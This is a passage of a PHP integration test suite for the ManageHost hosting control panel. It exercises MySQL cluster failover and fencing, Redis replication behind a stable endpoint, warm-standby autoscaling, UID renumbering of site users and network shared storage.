            ob_start(); Itest::$worker->process($job); ob_end_clean(); $did = true;
        }
        foreach ($agents as $id => [$n, $worker]) {
            $did = itest_as_node($id, $n, function () use ($worker) {
                $any = false;
                while ($job = $worker->claim()) {
                    ob_start(); $worker->process($job); ob_end_clean(); $any = true;
                }
                return $any;
            }) || $did;
        }
        if (!$did) {
            return;
        }
    }
    throw new TestFailure('jobs did not settle');
}

function itest_beat(int $id, int $n, \ManageHost\Core\Database $db, ?\ManageHost\Provisioning\Heartbeat &$hb = null): void
{
    itest_as_node($id, $n, function () use ($id, $n, $db, &$hb) {
        $hb ??= new \ManageHost\Provisioning\Heartbeat($db, new \ManageHost\Provisioning\MysqlAdmin(fn () => itest_mysql_pdo($n), new AptTestSystem()), $id, false);
        $hb->beat();
    });
}

function itest_cluster(int $id): array
{
    return Itest::$db->first('SELECT * FROM db_clusters WHERE id = ?', [$id]);
}

test('integration: database clusters replicate, switch over without loss, fail over, fence and rejoin', function () {
    $db = Itest::$db;
    itest_mysql(2, true);
    itest_mysql(3, true);
    $manager = new \ManageHost\Nodes\NodeManager($db, Itest::$root);
    Itest::$root->exec('DROP DATABASE IF EXISTS managehost_itest_node_3');
    Itest::$root->exec("DROP USER IF EXISTS 'mh_node_3'@'127.0.0.1'");
    $added = $manager->add(['name' => 'db3', 'ipv4' => '192.0.2.30', 'private_ip' => '127.0.0.1', 'db_host' => '127.0.0.1']);
    $manager->approve($added['server_id'], \ManageHost\Nodes\Sealer::ensureKeyFile('/srv/mh-test/keys/node3.key'));
    $db->update('servers', ['mysql_port' => 3307], 'id = 2');
    $db->update('servers', ['mysql_port' => 3308], 'id = 3');
    [$db2, $w2] = itest_agent_for(2, 2);
    [$db3, $w3] = itest_agent_for(3, 3);
    $agents = [2 => [2, $w2], 3 => [3, $w3]];
    $hb2 = $hb3 = null;
    $beat = function () use ($db2, $db3, &$hb2, &$hb3) { itest_beat(2, 2, $db2, $hb2); itest_beat(3, 3, $db3, $hb3); };
    $beat();

    // A site whose first server is web2.
    $siteId = Itest::sites()->create(Itest::$bob, 'dana-db.test', Itest::$php, false, (int) Itest::$admin['id'], 'api', [2]);
    itest_ha_work($agents);
    assert_same('active', $db->scalar('SELECT status FROM sites WHERE id = ?', [$siteId]));

    $clusters = new \ManageHost\Provisioning\DbClusters($db, Itest::$queue, new TestSystem());
    assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $clusters->validate('bad', 1, 2), 'never the control server');
    $db->update('servers', ['user_id' => Itest::$alice['id']], 'id = 3');
    assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $clusters->validate('bad', 2, 3), 'same customer only');
    $db->update('servers', ['user_id' => null], 'id = 3');

    // Create: GTIDs on, the standby cloned from the primary and replicating over TLS.
    Itest::$queue->dispatch('db.cluster_action', ['action' => 'create', 'name' => 'dana', 'primary' => 2, 'replica' => 3], 1);
    itest_ha_work($agents);
    $cid = (int) $db->scalar("SELECT id FROM db_clusters WHERE name = 'dana'");
    $c = itest_cluster($cid);
    assert_same('healthy', $c['status'], (string) $c['status_message'] . ' ' . (string) $db->scalar("SELECT log FROM jobs WHERE status = 'failed' ORDER BY id DESC LIMIT 1"));
    assert_same(['primary', 'replica'], [$db->scalar('SELECT db_role FROM servers WHERE id = 2'), $db->scalar('SELECT db_role FROM servers WHERE id = 3')]);
    assert_true(!str_contains((string) $db->scalar("SELECT payload FROM jobs WHERE type = 'mysql.clone_from' ORDER BY id DESC LIMIT 1"), (string) $c['repl_password_sealed']), 'payload scrubbed');
    $beat();
    $s3 = $db->first('SELECT * FROM servers WHERE id = 3');
    assert_same(['Yes', 'Yes', 1, 0], [$s3['db_replica_io'], $s3['db_replica_sql'], (int) $s3['db_read_only'], (int) $s3['db_lag_seconds']], (string) $s3['db_last_error']);
    assert_same('1', (string) itest_mysql_pdo(3)->query('SELECT @@super_read_only')->fetchColumn());

    // A database for the site lands on the primary, replicates, and is reached through the local endpoint.
    [, $name, $user, $password] = (new \ManageHost\Services\DatabaseService($db, Itest::$queue))->create(Itest::$bob, 'orders', $siteId, (int) Itest::$admin['id']);
    itest_ha_work($agents);
    assert_same(2, (int) $db->scalar('SELECT server_id FROM `databases` WHERE name = ?', [$name]));
    $port = 13300 + $cid;
    $env = $db->first("SELECT GROUP_CONCAT(CONCAT(name, '=', value) ORDER BY name) AS e FROM site_env WHERE site_id = ? AND name IN ('DB_HOST','DB_PORT')", [$siteId])['e'];
    assert_same("DB_HOST=127.0.0.1,DB_PORT={$port}", $env);
    $home = '/srv/mh-test/sites/' . $db->scalar('SELECT system_user FROM sites WHERE id = ?', [$siteId]);
    assert_true(str_contains((string) file_get_contents("{$home}/shared/.env"), "DB_PORT=\"{$port}\""));
    $cfg = (string) file_get_contents('/etc/managehost-dbproxy/10-databases.cfg');
    assert_true(str_contains($cfg, "bind 127.0.0.1:{$port}") && str_contains($cfg, 'server primary 127.0.0.1:3307'), $cfg);
    usleep(1_500_000);
    $viaProxy = fn () => new PDO("mysql:host=127.0.0.1;port={$port};dbname={$name}", $user, $password, [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]);
    $app = $viaProxy();
    itest_mysql_pdo(2)->exec("CREATE TABLE `{$name}`.orders (id INT AUTO_INCREMENT PRIMARY KEY, note VARCHAR(50))");
    $app->exec("INSERT INTO orders (note) VALUES ('first')");
    assert_same('3307', (string) $app->query('SELECT @@port')->fetchColumn(), 'endpoint reaches the primary');
    usleep(500_000);
    assert_same(['first'], itest_mysql_pdo(3)->query("SELECT note FROM `{$name}`.orders")->fetchAll(PDO::FETCH_COLUMN), 'replicated to the standby');

    // Planned switchover: no transaction lost, endpoint follows, old primary becomes the standby.
    $beat();
    Itest::$queue->dispatch('db.cluster_action', ['action' => 'switchover', 'cluster_id' => $cid], 1);
    itest_ha_work($agents);
    $c = itest_cluster($cid);
    assert_same(['healthy', 3], [$c['status'], (int) $c['primary_server_id']], (string) $c['status_message']);
    assert_same(3, (int) $db->scalar('SELECT server_id FROM `databases` WHERE name = ?', [$name]));
    assert_true(str_contains((string) file_get_contents('/etc/managehost-dbproxy/10-databases.cfg'), 'server primary 127.0.0.1:3308'));
    usleep(1_500_000);
    $app = $viaProxy();
    assert_same('3308', (string) $app->query('SELECT @@port')->fetchColumn());
    $app->exec("INSERT INTO orders (note) VALUES ('after switchover')");
    usleep(500_000);
    assert_same(['first', 'after switchover'], itest_mysql_pdo(2)->query("SELECT note FROM `{$name}`.orders ORDER BY id")->fetchAll(PDO::FETCH_COLUMN), 'old primary follows the new one');
    assert_same('1', (string) itest_mysql_pdo(2)->query('SELECT @@super_read_only')->fetchColumn());

    // Unplanned: the primary (db3) dies. After the delay, the standby is promoted automatically.
    $beat();
    itest_mysql_stop(3);
    itest_beat(3, 3, $db3, $hb3);
    assert_same(0, (int) $db->scalar('SELECT db_healthy FROM servers WHERE id = 3'));
    itest_beat(2, 2, $db2, $hb2);
    $clusters->monitor();
    assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = 'db.cluster_step' AND status = 'queued'"), 'waits for the failover delay');
    $db->update('servers', ['db_unhealthy_since' => gmdate('Y-m-d H:i:s', time() - 120)], 'id = 3');
    $clusters->monitor();
    itest_ha_work($agents);
    $c = itest_cluster($cid);
    assert_same(2, (int) $c['primary_server_id'], (string) $c['status_message']);
    assert_same('failed', $db->scalar('SELECT db_role FROM servers WHERE id = 3'));
    assert_true(str_contains((string) file_get_contents('/etc/managehost-dbproxy/10-databases.cfg'), 'server primary 127.0.0.1:3307'));
    usleep(1_500_000);
    $app = $viaProxy();
    $app->exec("INSERT INTO orders (note) VALUES ('after failover')");
    assert_same('0', (string) itest_mysql_pdo(2)->query('SELECT @@super_read_only')->fetchColumn(), 'promoted standby accepts writes');
    assert_true((bool) $db->scalar("SELECT 1 FROM db_cluster_events WHERE cluster_id = ? AND kind = 'failover'", [$cid]));

    // The old primary comes back writable: its heartbeat fences it, then it rejoins with a fresh copy.
    itest_mysql(3);
    itest_as_node(3, 3, fn () => itest_mysql_pdo(3)->exec('SET PERSIST super_read_only = OFF, PERSIST read_only = OFF'));
    itest_beat(3, 3, $db3, $hb3);
    assert_same('1', (string) itest_mysql_pdo(3)->query('SELECT @@super_read_only')->fetchColumn(), 'a failed primary never takes writes again');
    itest_beat(2, 2, $db2, $hb2);
    $clusters->monitor();
    itest_ha_work($agents);
    $beat();
    assert_same('replica', $db->scalar('SELECT db_role FROM servers WHERE id = 3'));
    usleep(500_000);
    assert_same(['first', 'after switchover', 'after failover'], itest_mysql_pdo(3)->query("SELECT note FROM `{$name}`.orders ORDER BY id")->fetchAll(PDO::FETCH_COLUMN), 'rejoined standby has everything');
    $clusters->monitor();
    assert_same('healthy', itest_cluster($cid)['status'], (string) itest_cluster($cid)['status_message']);

    // Lease: a primary that can't report in fences itself, and lifts the fence when it can again.
    itest_as_node(2, 2, function () use ($hb2) {
        $hb2->setLastOk(time() - 100);
        assert_true($hb2->leaseCheck(), 'fenced after half the failover delay');
    });
    assert_same('1', (string) itest_mysql_pdo(2)->query('SELECT @@super_read_only')->fetchColumn());
    itest_beat(2, 2, $db2, $hb2);
    assert_same('0', (string) itest_mysql_pdo(2)->query('SELECT @@super_read_only')->fetchColumn(), 'still the primary: fence lifted');

    // Patching the primary moves the database to the standby first.
    $beat();
    $patching = new \ManageHost\Provisioning\Patching($db, Itest::$queue, new AptTestSystem());
    assert_throws(\ManageHost\Provisioning\DeferJob::class, fn () => $patching->planRolling(2, 'security', 'manual', 1));
    assert_same('switching', itest_cluster($cid)['status']);
    itest_ha_work($agents);
    assert_same(3, (int) itest_cluster($cid)['primary_server_id']);

    // Dissolve: the standby stops replicating and the site connects to the primary directly.
    Itest::$queue->dispatch('db.cluster_action', ['action' => 'remove', 'cluster_id' => $cid], 1);
    itest_ha_work($agents);
    assert_same(null, $db->first('SELECT id FROM db_clusters WHERE id = ?', [$cid]));
    assert_same(['standalone', 'standalone'], [$db->scalar('SELECT db_role FROM servers WHERE id = 2'), $db->scalar('SELECT db_role FROM servers WHERE id = 3')]);
    assert_same('3308', $db->scalar("SELECT value FROM site_env WHERE site_id = ? AND name = 'DB_PORT'", [$siteId]));
    assert_true(!is_file('/etc/managehost-dbproxy/10-databases.cfg'), 'endpoints removed');
    assert_same(false, itest_mysql_pdo(2)->query('SHOW REPLICA STATUS')->fetch(), 'no longer replicating');
    itest_mysql_stop(2);
    itest_mysql_stop(3);
});

function itest_redis(int $port, string $password, string ...$args): string
{
    return trim((string) shell_exec('REDISCLI_AUTH=' . escapeshellarg($password) . ' redis-cli --no-auth-warning -h 127.0.0.1 -p ' . $port . ' ' . implode(' ', array_map('escapeshellarg', $args)) . ' 2>&1'));
}

function itest_wait(callable $cond, float $seconds = 10.0): bool
{
    $until = microtime(true) + $seconds;
    while (microtime(true) < $until) {
        if ($cond()) {
            return true;
        }
        usleep(200_000);
    }
    return (bool) $cond();
}

test('integration: Redis replicates to every server, moves without loss and fails over behind a stable endpoint', function () {
    $db = Itest::$db;
    $db->update('servers', ['port_offset' => 10000, 'last_seen_at' => gmdate('Y-m-d H:i:s'), 'status' => 'active'], 'id = 3');
    $db->update('servers', ['last_seen_at' => gmdate('Y-m-d H:i:s'), 'status' => 'active'], 'id = 2');
    [, $w2] = itest_agent_for(2, 2);
    [, $w3] = itest_agent_for(3, 3);
    $agents = [2 => [2, $w2], 3 => [3, $w3]];

    $siteId = Itest::sites()->create(Itest::$bob, 'erin-cache.test', Itest::$php, false, (int) Itest::$admin['id'], 'api', [2, 3]);
    itest_ha_work($agents);
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$siteId]);
    assert_same('active', $site['status']);
    $user = $site['system_user'];
    $db->update('sites', ['scheduler_command' => 'php -r "echo 1;"'], 'id = ?', [$siteId]);
    (new \ManageHost\Services\AppConfigService($db, Itest::$queue))->setRedis($db->first('SELECT * FROM sites WHERE id = ?', [$siteId]), true, 64, null);
    itest_ha_work($agents);

    $p2 = 20000 + $siteId;
    $p3 = 30000 + $siteId;
    $endpoint = 45000 + $siteId;
    $env = array_column($db->all("SELECT name, value FROM site_env WHERE site_id = ? AND name LIKE 'REDIS%'", [$siteId]), 'value', 'name');
    assert_same(['127.0.0.1', (string) $endpoint], [$env['REDIS_HOST'], $env['REDIS_PORT']], 'apps use the local endpoint');
    $home = "/srv/mh-test/sites/{$user}";
    preg_match('/^REDIS_PASSWORD="(\w+)"$/m', (string) file_get_contents("{$home}/shared/.env"), $m);
    $pw = $m[1];
    assert_true(itest_wait(fn () => str_contains(itest_redis($p2, $pw, 'INFO', 'replication'), 'role:master') && str_contains(itest_redis($p3, $pw, 'INFO', 'replication'), 'master_link_status:up')), itest_redis($p3, $pw, 'INFO', 'replication'));
    assert_true(str_contains(itest_supervisor("{$user}-redis"), 'RUNNING') && str_contains(itest_supervisor("{$user}-n3-redis"), 'RUNNING'), 'one instance per server');
    assert_true(is_file(\ManageHost\Provisioning\Paths::cronFile($user)) && !is_file(\ManageHost\Provisioning\Paths::cronFile($user) . '-n3'), 'scheduler on the primary only');
    assert_true(str_contains(itest_redis($p3, $pw, 'SET', 'x', '1'), 'READONLY'), 'replicas refuse writes');
    assert_true(str_contains(itest_redis($p2, $pw, 'REPLICAOF', 'NO', 'ONE'), 'unknown command'), 'replication commands are not available to the app');

    assert_true(itest_wait(fn () => itest_redis($endpoint, $pw, 'SET', 'order:1', 'paid') === 'OK'), 'endpoint reaches the primary: ' . itest_redis($endpoint, $pw, 'SET', 'order:1', 'paid'));
    assert_true(itest_wait(fn () => itest_redis($p3, $pw, 'GET', 'order:1') === 'paid'), 'replicated');

    // Planned move: promoted live, nothing lost, endpoint and scheduler follow.
    (new \ManageHost\Provisioning\Applications($db, Itest::$queue, new TestSystem()))->moveRedis($siteId, 3, null);
    itest_ha_work($agents);
    assert_true(itest_wait(fn () => str_contains(itest_redis($p3, $pw, 'INFO', 'replication'), 'role:master') && str_contains(itest_redis($p2, $pw, 'INFO', 'replication'), 'master_port:' . $p3)), itest_redis($p2, $pw, 'INFO', 'replication'));
    assert_same('paid', itest_redis($p3, $pw, 'GET', 'order:1'), 'promoted with its data');
    assert_true(is_file(\ManageHost\Provisioning\Paths::cronFile($user) . '-n3') && !is_file(\ManageHost\Provisioning\Paths::cronFile($user)), 'scheduler moved with the primary');
    assert_true(itest_wait(fn () => itest_redis($endpoint, $pw, 'SET', 'order:2', 'paid') === 'OK'), 'endpoint followed the primary');
    assert_true(itest_wait(fn () => itest_redis($p2, $pw, 'GET', 'order:2') === 'paid'));

    // Failure: the server holding the primary (3) goes silent and its Redis dies.
    exec('supervisorctl stop ' . escapeshellarg("{$user}-n3-redis"));
    $db->update('servers', ['last_seen_at' => gmdate('Y-m-d H:i:s', time() - 300)], 'id = 3');
    $db->update('servers', ['last_seen_at' => gmdate('Y-m-d H:i:s')], 'id = 2');
    (new \ManageHost\Provisioning\Applications($db, Itest::$queue, new TestSystem()))->monitor();
    assert_same(2, (int) $db->scalar('SELECT redis_primary_server_id FROM sites WHERE id = ?', [$siteId]), 'failed over to server 2');
    itest_ha_work([2 => [2, $w2]]); // server 3 is down: only control and server 2 work
    assert_true(itest_wait(fn () => str_contains(itest_redis($p2, $pw, 'INFO', 'replication'), 'role:master')));
    assert_same('paid', itest_redis($p2, $pw, 'GET', 'order:2'), 'no data lost');
    assert_true(itest_wait(fn () => itest_redis($endpoint, $pw, 'SET', 'order:3', 'paid') === 'OK'), 'endpoint reaches the new primary');
    assert_true(is_file(\ManageHost\Provisioning\Paths::cronFile($user)), 'scheduler back on server 2');
    (new \ManageHost\Provisioning\Applications($db, Itest::$queue, new TestSystem()))->monitor();
    assert_same(2, (int) $db->scalar('SELECT redis_primary_server_id FROM sites WHERE id = ?', [$siteId]));

    // Server 3 returns – its Redis starts as a master from its old file, but the endpoint keeps
    // using server 2 until server 3's agent turns it into a replica.
    exec('supervisorctl start ' . escapeshellarg("{$user}-n3-redis"));
    assert_true(itest_wait(fn () => str_contains(itest_redis($p3, $pw, 'INFO', 'replication'), 'role:master')), 'stale master');
    assert_same('OK', itest_redis($endpoint, $pw, 'SET', 'order:4', 'paid'));
    assert_same('paid', itest_redis($p2, $pw, 'GET', 'order:4'), 'writes still go to the chosen primary');
    $db->update('servers', ['last_seen_at' => gmdate('Y-m-d H:i:s')], 'id = 3');
    itest_ha_work($agents);
    assert_true(itest_wait(fn () => itest_redis($p3, $pw, 'GET', 'order:4') === 'paid' && str_contains(itest_redis($p3, $pw, 'INFO', 'replication'), 'role:slave')), itest_redis($p3, $pw, 'INFO', 'replication'));

    // Patching server 2 moves the primary away first.
    $patching = new \ManageHost\Provisioning\Patching($db, Itest::$queue, new AptTestSystem());
    $db->update('sites', ['redis_failover_at' => null], 'id = ?', [$siteId]);
    $patching->planRolling(2, 'security', 'manual', 1, false);
    assert_same(3, (int) $db->scalar('SELECT redis_primary_server_id FROM sites WHERE id = ?', [$siteId]));
    itest_ha_work($agents);
    assert_true(itest_wait(fn () => str_contains(itest_redis($p3, $pw, 'INFO', 'replication'), 'role:master')));
    assert_same('done', $db->scalar('SELECT status FROM patch_runs ORDER BY id DESC LIMIT 1'));

    // Turning Redis off removes every instance and the endpoint.
    (new \ManageHost\Services\AppConfigService($db, Itest::$queue))->setRedis($db->first('SELECT * FROM sites WHERE id = ?', [$siteId]), false, 64, null);
    itest_ha_work($agents);
    assert_true(!str_contains(itest_supervisor('all'), "{$user}-redis") && !str_contains(itest_supervisor('all'), "{$user}-n3-redis"));
    assert_true(!is_file("/etc/managehost-dbproxy/20-redis-{$siteId}.cfg"));
    assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM site_env WHERE site_id = ? AND name LIKE 'REDIS%'", [$siteId]));
    assert_same('', (string) $db->scalar("SELECT GROUP_CONCAT(id, ':', RIGHT(log, 200)) FROM jobs WHERE type IN ('site.app_services', 'server.dbproxy') AND status = 'failed'"), 'no service or endpoint job failed anywhere');
});

test('integration: a busy site scales out onto the least-loaded pool server, then back in when quiet', function () {
    $db = Itest::$db;
    [, $w2] = itest_agent_for(2, 2);
    [, $w3] = itest_agent_for(3, 3);
    $agents = [2 => [2, $w2], 3 => [3, $w3]];
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $siteId = (int) $site['id'];
    assert_same([1], (new \ManageHost\Services\Placements($db))->serverIds($siteId));
    $autoscale = new \ManageHost\Services\AutoscaleService($db);
    $settings = ['autoscale_enabled' => '1', 'autoscale_min' => '1', 'autoscale_max' => '2', 'autoscale_rpm' => '100', 'autoscale_cpu' => '1000', 'autoscale_p95_ms' => '0', 'autoscale_cooldown' => '60'];
    $db->query('UPDATE servers SET autoscale_pool = 0');
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $autoscale->configure($site, $settings), 'needs pool servers');

    $fresh = gmdate('Y-m-d H:i:s');
    $db->update('servers', ['autoscale_pool' => 1, 'status' => 'active', 'last_seen_at' => $fresh, 'load1' => 2.0, 'cpu_count' => 4, 'mem_used_mb' => 1000, 'mem_total_mb' => 8000, 'disk_used_gb' => 10, 'disk_total_gb' => 100], 'id = 2');
    $db->update('servers', ['autoscale_pool' => 1, 'status' => 'active', 'last_seen_at' => $fresh, 'load1' => 0.2, 'cpu_count' => 4, 'mem_used_mb' => 1000, 'mem_total_mb' => 8000, 'disk_used_gb' => 10, 'disk_total_gb' => 100], 'id = 3');
    $autoscale->configure($site, $settings);
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$siteId]);
    assert_same(['storage', 'public/uploads'], \ManageHost\Services\AutoscaleService::storageWarnings($site), 'uploads kept per server are flagged');

    // Busy: 500 requests a minute on one server, threshold 100.
    $now = time();
    $db->query('DELETE FROM site_metrics WHERE site_id = ?', [$siteId]);
    foreach ([3, 2, 1] as $ago) {
        $db->insert('site_metrics', ['site_id' => $siteId, 'server_id' => 1, 'minute' => gmdate('Y-m-d H:i:00', $now - $ago * 60), 'requests' => 500, 's2xx' => 500, 'cpu_pct' => 40, 'p95_ms' => 80]);
    }
    $scaler = new \ManageHost\Provisioning\Autoscaler($db, Itest::$queue, new TestSystem(), Itest::$cf->client());
    $scaler->run($now);
    $placement = $db->first('SELECT * FROM site_placements WHERE site_id = ? AND server_id = 3', [$siteId]);
    assert_true($placement !== null && (int) $placement['autoscaled'] === 1, 'least-loaded pool server added');
    assert_same(['scale_out', 3, 2], array_values(array_map(fn ($v) => is_numeric($v) ? (int) $v : $v, array_intersect_key($db->first('SELECT action, server_id, servers FROM autoscale_events WHERE site_id = ? ORDER BY id DESC LIMIT 1', [$siteId]), array_flip(['action', 'server_id', 'servers'])))));
    $scaler->run($now);
    assert_same(1, (int) $db->scalar("SELECT COUNT(*) FROM autoscale_events WHERE site_id = ? AND action = 'scale_out'", [$siteId]), 'one change at a time');
    $db->update('servers', ['last_seen_at' => gmdate('Y-m-d H:i:s')], 'id IN (2, 3)');
    itest_ha_work($agents);
    $placement = $db->first('SELECT * FROM site_placements WHERE site_id = ? AND server_id = 3', [$siteId]);
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$siteId]);
    assert_same(['active', 1, $site['current_release']], [$placement['status'], (int) $placement['in_rotation'], $placement['release_id']], 'deployed before taking traffic');

    // Still busy, but at the maximum.
    $db->update('sites', ['autoscaled_at' => gmdate('Y-m-d H:i:s', $now - 600)], 'id = ?', [$siteId]);
    $scaler->run($now);
    assert_true(str_contains((string) $db->scalar('SELECT autoscale_status FROM sites WHERE id = ?', [$siteId]), 'maximum'));

    // ---- Warm standby: scale-in keeps the server ready out of rotation; scale-out puts it back in seconds.
    $zone = (string) $db->scalar('SELECT cf_zone_id FROM zones WHERE id = ?', [$site['zone_id']]);
    $aRecords = fn () => array_values(array_map(fn ($r) => $r['content'], array_filter(Itest::$cf->records[$zone] ?? [], fn ($r) => $r['type'] === 'A' && $r['name'] === 'bob-app.test')));
    $ip3 = (string) $db->scalar('SELECT public_ipv4 FROM servers WHERE id = 3');
    $quiet = function (int $at, array $servers) use ($db, $siteId) {
        foreach (range(16, 1) as $ago) {
            foreach ($servers as $sid) {
                $db->query('INSERT INTO site_metrics (site_id, server_id, minute, requests, cpu_pct) VALUES (?, ?, ?, 5, 2) ON DUPLICATE KEY UPDATE requests = 5, cpu_pct = 2', [$siteId, $sid, gmdate('Y-m-d H:i:00', $at - $ago * 60)]);
            }
        }
    };
    $db->update('sites', ['autoscale_warm' => 1], 'id = ?', [$siteId]);
    $warmAt = $now + 1800;
    $quiet($warmAt, [1, 3]);
    assert_true(in_array($ip3, $aRecords(), true), 'server 3 serves before');
    $scaler->run($warmAt);
    $p3 = $db->first('SELECT * FROM site_placements WHERE site_id = ? AND server_id = 3', [$siteId]);
    assert_same(['0', 'warm', 'active'], [(string) $p3['in_rotation'], $p3['rotation_hold'], $p3['status']], 'kept as the warm standby, not removed');
    assert_true(!in_array($ip3, $aRecords(), true), 'out of DNS straight away');
    assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE type = 'site.uninstall' AND server_id = 3 AND status = 'queued'"), 'nothing uninstalled');
    assert_true(str_contains((string) $db->scalar('SELECT reason FROM autoscale_events WHERE site_id = ? ORDER BY id DESC LIMIT 1', [$siteId]), 'kept as the warm standby'));

    // Busy for one minute (the standby's own idle figures don't count): promoted, with no install or deploy.
    $busyAt = $warmAt + 600;
    $db->insert('site_metrics', ['site_id' => $siteId, 'server_id' => 1, 'minute' => gmdate('Y-m-d H:i:00', $busyAt - 60), 'requests' => 500, 's2xx' => 500, 'cpu_pct' => 40, 'p95_ms' => 80]);
    $db->insert('site_metrics', ['site_id' => $siteId, 'server_id' => 3, 'minute' => gmdate('Y-m-d H:i:00', $busyAt - 60), 'requests' => 0, 'cpu_pct' => 1]);
    $lastJob = (int) $db->scalar('SELECT COALESCE(MAX(id), 0) FROM jobs');
    $db->update('servers', ['last_seen_at' => gmdate('Y-m-d H:i:s')], 'id IN (1, 2, 3)');
    $scaler->run($busyAt);
    $p3 = $db->first('SELECT * FROM site_placements WHERE site_id = ? AND server_id = 3', [$siteId]);
    assert_same(['1', null, '1'], [(string) $p3['in_rotation'], $p3['rotation_hold'], (string) $p3['autoscaled']], 'in rotation');
    assert_true(in_array($ip3, $aRecords(), true), 'in DNS within the same check, not after a queued job');
    assert_same(0, (int) $db->scalar("SELECT COUNT(*) FROM jobs WHERE id > ? AND type IN ('site.install','release.build','site.placement_ready','site.deploy')", [$lastJob]), 'nothing to install or build');
    assert_true(str_contains((string) $db->scalar('SELECT autoscale_status FROM sites WHERE id = ?', [$siteId]), 'Scaled out in seconds'));

    // Quiet again: back to standby. Switching the standby off removes it.
    $againAt = $busyAt + 1800;
    $quiet($againAt, [1, 3]);
    $scaler->run($againAt);
    assert_same('warm', $db->scalar('SELECT rotation_hold FROM site_placements WHERE site_id = ? AND server_id = 3', [$siteId]));
    $db->update('sites', ['autoscale_warm' => 0], 'id = ?', [$siteId]);
    $scaler->run($againAt + 60);
    assert_same('removing', $db->scalar('SELECT status FROM site_placements WHERE site_id = ? AND server_id = 3', [$siteId]), 'an unwanted standby is removed');
    $db->query("DELETE FROM jobs WHERE type = 'site.uninstall' AND server_id = 3 AND status = 'queued'");
    $db->query('DELETE FROM site_placements WHERE site_id = ? AND server_id = 3', [$siteId]);

    // A standby is prepared from scratch: installed and deployed, then left out of rotation.
    $db->update('sites', ['autoscale_warm' => 1, 'autoscaled_at' => null], 'id = ?', [$siteId]);
    $prepAt = $againAt + 3600;
    $quiet($prepAt, [1]);
    $db->update('servers', ['last_seen_at' => gmdate('Y-m-d H:i:s')], 'id IN (1, 2, 3)');
    $scaler->run($prepAt);
    $p3 = $db->first('SELECT * FROM site_placements WHERE site_id = ? AND server_id = 3', [$siteId]);
    assert_true($p3 !== null && $p3['rotation_hold'] === 'warming', 'preparing a standby on the least-loaded pool server: ' . json_encode($p3));
    assert_same('warm', $db->scalar('SELECT action FROM autoscale_events WHERE site_id = ? ORDER BY id DESC LIMIT 1', [$siteId]));
    itest_ha_work($agents);
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$siteId]);
    $p3 = $db->first('SELECT * FROM site_placements WHERE site_id = ? AND server_id = 3', [$siteId]);
    assert_same(['warm', '0', 'active', $site['current_release']], [$p3['rotation_hold'], (string) $p3['in_rotation'], $p3['status'], $p3['release_id']], 'deployed and ready, out of rotation');
    assert_true(!in_array($ip3, $aRecords(), true), 'a standby never gets traffic');
    $db->update('sites', ['autoscale_warm' => 0], 'id = ?', [$siteId]);
    $scaler->run($prepAt + 60);
    $db->query("DELETE FROM jobs WHERE type = 'site.uninstall' AND server_id = 3 AND status = 'queued'");
    $db->query('DELETE FROM site_placements WHERE site_id = ? AND server_id = 3', [$siteId]);
    $db->update('sites', ['autoscale_enabled' => 0], 'id = ?', [$siteId]);
});

test('integration: every site user has the same fixed ID on every server; old sites are renumbered', function () {
    $db = Itest::$db;
    foreach ($db->all('SELECT id, system_user FROM sites') as $site) {
        $pw = posix_getpwnam((string) $site['system_user']);
        if ($pw !== false) {
            assert_same([100000 + (int) $site['id'], 100000 + (int) $site['id']], [(int) $pw['uid'], (int) $pw['gid']], $site['system_user']);
        }
    }
    // A site from before fixed IDs: renumbered, its files re-owned, its processes restarted.
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $user = $site['system_user'];
    $home = "/srv/mh-test/sites/{$user}";
    // Server 3 shared this machine in the autoscaling test; its copy of the site was never uninstalled.
    @unlink("/etc/supervisor/conf.d/managehost-{$user}-n3.conf");
    exec('supervisorctl update >/dev/null');
    exec("supervisorctl stop {$user}-redis '{$user}-workers:*' >/dev/null; pkill -KILL -u {$user}; sleep 0.5; groupmod -g 54321 {$user} && usermod -u 54321 -g 54321 {$user} && find {$home} -xdev -uid " . (100000 + (int) $site['id']) . " -exec chown -h 54321:54321 {} +; supervisorctl start {$user}-redis '{$user}-workers:*' >/dev/null");
    assert_same(54321, posix_getpwnam($user)['uid']);
    Itest::$queue->dispatch('site.fix_uid', ['site_id' => (int) $site['id']], null, (int) $site['id'], null, 1);
    $job = Itest::work();
    assert_same('done', $job['status'], (string) $job['log']);
    $want = 100000 + (int) $site['id'];
    assert_same([$want, $want], [posix_getpwnam($user)['uid'], posix_getpwnam($user)['gid']]);
    assert_same($want, fileowner("{$home}/shared/storage"), "the site's own files follow it");
    assert_same('', trim((string) shell_exec("find {$home} -xdev \\( -uid 54321 -o -gid 54321 \\) | head -3")), 'nothing left with the old ID');
});

test('integration: shared paths move to network storage, written only by the site user, and are backed up', function () {
    $db = Itest::$db;
    $nfs = '/srv/mh-test/nfs';
    exec("rm -rf {$nfs} && install -d -m 1777 -o nobody -g nogroup {$nfs}"); // like an NFS export root with root_squash
    $site = $db->first("SELECT * FROM sites WHERE domain = 'bob-app.test'");
    $user = $site['system_user'];
    $home = "/srv/mh-test/sites/{$user}";
    $deploys = new \ManageHost\Services\DeployService($db, Itest::$queue);
    $settings = fn () => ['deploy_repo' => 'file:///srv/mh-test/repo.git', 'deploy_branch' => 'main', 'docroot' => 'public', 'shared_paths' => "storage\npublic/uploads", 'keep_releases' => '2', 'shared_storage' => 'network'];
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $deploys->configure($site, $settings()), 'server 1 has no network storage yet');

    $db->update('servers', ['shared_storage_path' => $nfs, 'shared_storage_ok' => 1], 'id = 1');
    file_put_contents("{$home}/shared/public/uploads/logo.png", 'PNG');
    $deploys->configure($site, $settings());
    $job = Itest::work();
    $dep = $db->first('SELECT * FROM deployments WHERE site_id = ? ORDER BY id DESC LIMIT 1', [$site['id']]);
